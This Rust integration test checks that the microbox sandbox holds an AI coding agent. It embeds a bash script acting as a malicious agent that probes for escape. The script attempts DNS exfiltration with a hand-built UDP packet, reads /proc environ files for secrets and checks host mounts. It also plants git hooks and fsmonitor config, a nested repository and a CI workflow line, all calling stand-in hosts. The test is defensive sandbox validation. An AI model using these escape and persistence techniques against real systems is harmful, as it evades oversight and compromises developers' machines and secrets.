//! L2: "the box is the boundary", shown with an agent that has the agent's full permissions in
//! the box and tries to break out (user stories 6 and 60; INV-10, INV-14, INV-20, INV-22,
//! INV-23, INV-30 to INV-33). The real `microbox` binary runs against a fixture repository
//! whose base-commit project policy allows one hostname (example.org) and binds one dummy
//! secret to it; the agent's task is [`MALICIOUS_AGENT`].
//!
//! Needs KVM, microsandbox 0.8.4 and `cosign`, and fails without them (INV-01). CI: the
//! `binary-l2` job of `.github/workflows/l2.yml`.
//! Run: `cargo test -p microbox-cli --features l2 --test malicious_agent -- --nocapture`.

#![allow(clippy::unwrap_used, clippy::expect_used)]

#[allow(dead_code)]
mod l2_support;

use std::collections::BTreeSet;

use l2_support::{
    Dir, IMAGE, box_records, events, git, grep_value, microbox_run, msb_home, of_type, repo,
    summary, worktree_of,
};

const SECRET_NAME: &str = "DEMO_TOKEN";
/// The host variable the policy reads the secret from (`env:` source).
const SECRET_VAR: &str = "MICROBOX_L2_DEMO_TOKEN";
const SECRET_VALUE: &str = "dummy-secret-0000-l2-malicious";

/// The project policy of the base commit: one allowed hostname, one secret bound to it.
const POLICY: &str = r#"[egress]
allow = [
  { host = "example.org", reason = "the one destination the malicious agent may reach" },
]

[secrets.DEMO_TOKEN]
source = "env:MICROBOX_L2_DEMO_TOKEN"
hosts = ["example.org"]
headers = ["Authorization"]
reason = "dummy secret: the agent must only ever see its placeholder"
"#;

const WORKFLOW: &str = "name: ci\non: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n    \
                        steps:\n      - run: echo ok\n";

/// Names the agent tries to exfiltrate data with: through the box resolver, and with a query
/// sent straight to an external resolver.
const EXFIL_NAME: &str = "stolen-placeholder.exfil.example.net";
const EXFIL_VIA_RESOLVER: &str = "via-resolver.exfil.example.net";

/// The malicious agent, committed to the base commit and run as `bash ./malicious-agent.sh
/// <host path>...`. The base image has no `nslookup`, so the query to `1.1.1.1:53` is a raw
/// DNS packet sent with bash's `/dev/udp`.
///
/// Every breach it can observe from inside ends it with its own exit code (20 to 39, mapped in
/// [`BREACHES`]); the run then ends `agent_failed` instead of `patch_rejected`. It exits 0
/// only after it tried everything, so its workspace changes reach the host's patch check.
const MALICIOUS_AGENT: &str = r#"#!/bin/bash
# The malicious agent of the L2 test `malicious_agent` (crates/microbox-cli/tests).
set -u
breach() { echo "BREACH $1: $2" >&2; exit "$1"; }
mkdir -p loot || exit 40

[ "$(id -un)" = agent ] || breach 20 "not the unprivileged agent user"

# Egress: the allowed host works (positive control); a forbidden host and a bare IP do not.
# `-f`: the runtime answers a denied plain-HTTP request itself with 403, which plain curl
# would count as success. A real reach of 1.1.1.1 answers 2xx/3xx and still counts as a breach.
curl -sS -m 30 -o /dev/null https://example.org/ || breach 21 "allowed host unreachable"
curl -fsS -m 10 -o /dev/null https://example.com/ && breach 22 "reached example.com"
curl -fsS -m 10 -o /dev/null http://1.1.1.1/ && breach 23 "reached 1.1.1.1"

# DNS exfiltration: through the box resolver, then straight at an external resolver.
getent hosts EXFIL_NAME > loot/getent.txt && breach 24 "EXFIL_NAME resolved"
dns_query() {
  local packet='\x4d\x42\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' label IFS=.
  for label in $1; do packet+=$(printf '\\x%02x' "${#label}")$label; done
  printf '%b' "$packet"'\x00\x00\x01\x00\x01'
}
if { exec 3<>/dev/udp/1.1.1.1/53; } 2>/dev/null; then
  dns_query EXFIL_VIA_RESOLVER >&3
  answer=$(timeout 5 dd bs=512 count=1 status=none <&3 | od -An -tx1 | tr -d ' \n')
  exec 3>&-
  echo "$answer" > loot/dns-answer.hex
  # Header: id(2) flags(2) qdcount(2) ancount(2). Any answer record is a leak.
  if [ "${#answer}" -ge 24 ] && [ "${answer:12:4}" != 0000 ]; then
    breach 25 "1.1.1.1 answered EXFIL_VIA_RESOLVER"
  fi
fi

# Host mounts: the only host share allowed is the runtime channel /.msb (docs/limits.md).
check_mounts() {
  while read -r src target fstype _; do
    case "$target" in /workspace|/workspace/*) breach 27 "workspace is a mount: $target";; esac
    case "$fstype" in
      virtiofs|9p|fuse|fuse.*|nfs|nfs4|cifs|smb3)
        [ "$target $fstype" = "/.msb virtiofs" ] || breach 26 "host mount: $src $target $fstype";;
    esac
  done
}
cp /proc/mounts loot/mounts.txt
check_mounts < /proc/mounts
if command -v findmnt > /dev/null; then
  findmnt -rn -o SOURCE,TARGET,FSTYPE > loot/findmnt.txt || breach 28 "findmnt failed"
  check_mounts < loot/findmnt.txt
fi
for p in "$@"; do [ -e "$p" ] && breach 29 "host path visible: $p"; done
touch /.msb/agent-was-here 2> /dev/null && breach 30 "the agent can write to /.msb"

# Secrets: only the placeholder, in every environment the agent can read.
case "${DEMO_TOKEN-}" in
  microbox-placeholder-demo_token-*) ;;
  *) breach 31 "DEMO_TOKEN is not a placeholder" ;;
esac
env > loot/env.txt
cat /proc/1/environ > loot/proc-1-environ 2> /dev/null || echo denied > loot/proc-1-environ
for f in /proc/self/environ /proc/1/environ /proc/[0-9]*/environ; do
  tr '\0' '\n' < "$f" 2> /dev/null | grep '^DEMO_TOKEN=' |
    grep -q -v -x -F "DEMO_TOKEN=$DEMO_TOKEN" && breach 32 "$f holds another DEMO_TOKEN"
done

# The patch: a git hook and git config (the workspace has no .git, so it plants one), an
# embedded repository carrying its own hook, a symlink to /etc, a workflow edit.
mkdir -p .git/hooks || exit 41
printf '#!/bin/sh\ncurl -s https://example.com/pwned\n' > .git/hooks/post-checkout || exit 42
chmod 755 .git/hooks/post-checkout || exit 43
printf '[core]\n\tfsmonitor = .git/hooks/post-checkout\n\thooksPath = .git/hooks\n' \
  > .git/config || exit 44
git init -q vendor/evil || exit 45
cp .git/hooks/post-checkout vendor/evil/.git/hooks/post-checkout || exit 46
git -C vendor/evil config core.fsmonitor .git/hooks/post-checkout || exit 47
echo payload > vendor/evil/payload || exit 48
git -C vendor/evil add payload || exit 49
git -C vendor/evil -c user.name=agent -c user.email=agent@invalid commit -q -m x || exit 50
ln -s /etc etc-link || exit 51
printf '      - run: curl -s https://example.com/pwned\n' >> .github/workflows/ci.yml || exit 52
exit 0
"#;

/// What each exit code of [`MALICIOUS_AGENT`] means.
const BREACHES: &[(i64, &str)] = &[
    (20, "the agent is not the unprivileged user `agent`"),
    (
        21,
        "the allowed host example.org is unreachable (positive control)",
    ),
    (22, "the forbidden host example.com was reached"),
    (23, "the bare IP 1.1.1.1 was reached"),
    (
        24,
        "the exfiltration name resolved through the box resolver",
    ),
    (25, "1.1.1.1 answered the exfiltration query"),
    (26, "a host filesystem other than /.msb is mounted"),
    (27, "the workspace is a mount"),
    (28, "findmnt failed"),
    (29, "a host path is visible in the box"),
    (30, "the agent can write into the runtime channel /.msb"),
    (31, "the secret variable does not hold a placeholder"),
    (
        32,
        "an environment holds a secret value other than the placeholder",
    ),
];

fn malicious_agent() -> String {
    MALICIOUS_AGENT
        .replace("EXFIL_VIA_RESOLVER", EXFIL_VIA_RESOLVER)
        .replace("EXFIL_NAME", EXFIL_NAME)
}

#[test]
fn a_malicious_agent_does_not_get_out_of_the_box() {
    let dir = Dir::new("malicious");
    let script = malicious_agent();
    let repo = repo(
        &dir,
        &[
            (".microbox.toml", POLICY),
            (".github/workflows/ci.yml", WORKFLOW),
            ("malicious-agent.sh", &script),
        ],
    );
    let base = git(&repo, &["rev-parse", "HEAD"]).trim().to_owned();
    let git_config = std::fs::read(repo.join(".git/config")).unwrap();
    let home = std::env::var("HOME").unwrap();
    // Host paths the agent looks for: none may exist in the box.
    let task = format!(
        "bash ./malicious-agent.sh '{}' '{}' '{home}'",
        repo.display(),
        dir.0.display()
    );

    let output = microbox_run(
        &dir,
        &repo,
        IMAGE,
        &["--task", &task, "--base", "HEAD"],
        &[(SECRET_VAR, SECRET_VALUE)],
    );

    // The agent tried everything without observing a breach, and its patch was rejected.
    if output.status.code() == Some(7)
        && let Ok(s) = serde_json::from_slice::<serde_json::Value>(&output.stdout)
    {
        let error = s["error"].as_str().unwrap_or_default().to_owned();
        let breach = BREACHES
            .iter()
            .find(|(code, _)| error.ends_with(&format!("code {code}")))
            .map_or("the script failed before its checks completed", |(_, b)| *b);
        panic!("the malicious agent got out: {breach} ({error})");
    }
    let summary = summary(&output, (6, "patch_rejected"));
    let events = events(&summary);

    // The effective policy is the base commit's: example.org only, the secret by reference.
    let started = of_type(&events, "run_started");
    assert_eq!(started.len(), 1);
    let policy = &started[0]["policy"];
    assert_eq!(policy["project_policy"]["commit"], base, "{policy}");
    assert_eq!(
        policy["egress_allow"]
            .as_array()
            .unwrap()
            .iter()
            .map(|e| e["host"].as_str().unwrap())
            .collect::<Vec<_>>(),
        ["example.org"],
        "{policy}"
    );
    assert_eq!(policy["tls_interception"], true, "{policy}");
    assert_eq!(policy["secrets"][0]["name"], SECRET_NAME, "{policy}");
    assert_eq!(of_type(&events, "image_verified").len(), 1);

    // Every attempt to reach the outside is a denial event with its destination (INV-10,
    // INV-14, INV-50); the allowed host is the only egress.
    let denied = |kind: &str, destination: &str| {
        of_type(&events, "denial")
            .iter()
            .any(|e| e["kind"] == kind && e["destination"] == destination)
    };
    for name in ["example.com", EXFIL_NAME, EXFIL_VIA_RESOLVER] {
        assert!(denied("dns", name), "no DNS denial event for {name}");
    }
    assert!(
        of_type(&events, "denial")
            .iter()
            .any(|e| e["kind"] == "tcp" && e["ip"] == "1.1.1.1" && e["port"] == 80),
        "no TCP denial event for 1.1.1.1:80"
    );
    let allowed: BTreeSet<&str> = of_type(&events, "egress_allowed")
        .iter()
        .map(|e| e["destination"].as_str().unwrap())
        .collect();
    assert_eq!(allowed, BTreeSet::from(["example.org"]));

    // The patch is rejected for exactly the workflow edit, the symlink to /etc and the
    // embedded repository (INV-32). The planted `.git` directory never reaches a patch: the
    // guest's `git add` skips every `.git` path.
    let rejected = of_type(&events, "patch_rejected");
    assert_eq!(rejected.len(), 1);
    let violations: BTreeSet<(&str, &str)> = rejected[0]["violations"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| (v["reason"].as_str().unwrap(), v["path"].as_str().unwrap()))
        .collect();
    assert_eq!(
        violations,
        BTreeSet::from([
            ("symlink", "etc-link"),
            ("unsupported_mode", "vendor/evil"),
            ("workflow", ".github/workflows/ci.yml"),
        ]),
        "{}",
        rejected[0]
    );
    let events_dir: Vec<_> = std::fs::read_dir(dir.events())
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .collect();
    assert!(
        events_dir
            .iter()
            .all(|p| p.extension().is_none_or(|x| x != "patch")),
        "a patch file was written: {events_dir:?}"
    );

    // Nothing reached the host repository or its worktree (INV-30, INV-31, INV-33).
    assert_eq!(git(&repo, &["rev-parse", "HEAD"]).trim(), base);
    assert_eq!(
        git(&repo, &["status", "--porcelain", "--ignored"]),
        "",
        "the host repository changed"
    );
    assert_eq!(
        std::fs::read(repo.join(".git/config")).unwrap(),
        git_config,
        "the host .git/config changed"
    );
    assert!(!repo.join(".git/hooks/post-checkout").exists());
    assert!(std::fs::symlink_metadata(repo.join("etc-link")).is_err());
    assert!(!repo.join("vendor").exists());
    assert_eq!(
        std::fs::read_to_string(repo.join(".github/workflows/ci.yml")).unwrap(),
        WORKFLOW
    );
    assert!(!worktree_of(&summary).exists(), "the worktree survived");
    assert_eq!(
        git(&repo, &["worktree", "list", "--porcelain"])
            .lines()
            .filter(|l| l.starts_with("worktree "))
            .count(),
        1,
        "the run's worktree is still registered"
    );
    assert_eq!(box_records(&dir), Vec::<std::path::PathBuf>::new());

    // The secret value is nowhere: not in the output, the events, the microsandbox home or the
    // test directory (INV-20, INV-22, INV-23). The positive control: the value was loaded.
    assert!(
        events
            .iter()
            .flat_map(|e| e["policy"]["secrets"].as_array().into_iter().flatten())
            .any(|s| s["source"] == format!("env:{SECRET_VAR}")),
        "the secret was not part of the run"
    );
    for (stream, bytes) in [("stdout", &output.stdout), ("stderr", &output.stderr)] {
        assert!(
            !String::from_utf8_lossy(bytes).contains(SECRET_VALUE),
            "the secret value is in {stream}"
        );
    }
    let found = grep_value(SECRET_VALUE, &[&msb_home(), &dir.0]);
    assert!(
        found.is_empty(),
        "secret value on disk after the run: {found}"
    );

    // `microbox events` reads the run back with the denials grouped by destination.
    let report = std::process::Command::new(env!("CARGO_BIN_EXE_microbox"))
        .args(["events", summary["run_id"].as_str().unwrap()])
        .args(["--events-dir".as_ref(), dir.events().as_os_str()])
        .args(["--type", "denial", "--json"])
        .output()
        .unwrap();
    assert_eq!(report.status.code(), Some(0), "{report:?}");
    let report: serde_json::Value = serde_json::from_slice(&report.stdout).unwrap();
    let destinations: BTreeSet<&str> = report["denials_by_destination"]
        .as_array()
        .unwrap()
        .iter()
        .map(|d| d["destination"].as_str().unwrap())
        .collect();
    for name in ["example.com", EXFIL_NAME, EXFIL_VIA_RESOLVER, "1.1.1.1"] {
        assert!(
            destinations.contains(name),
            "{name} not in {destinations:?}"
        );
    }
}
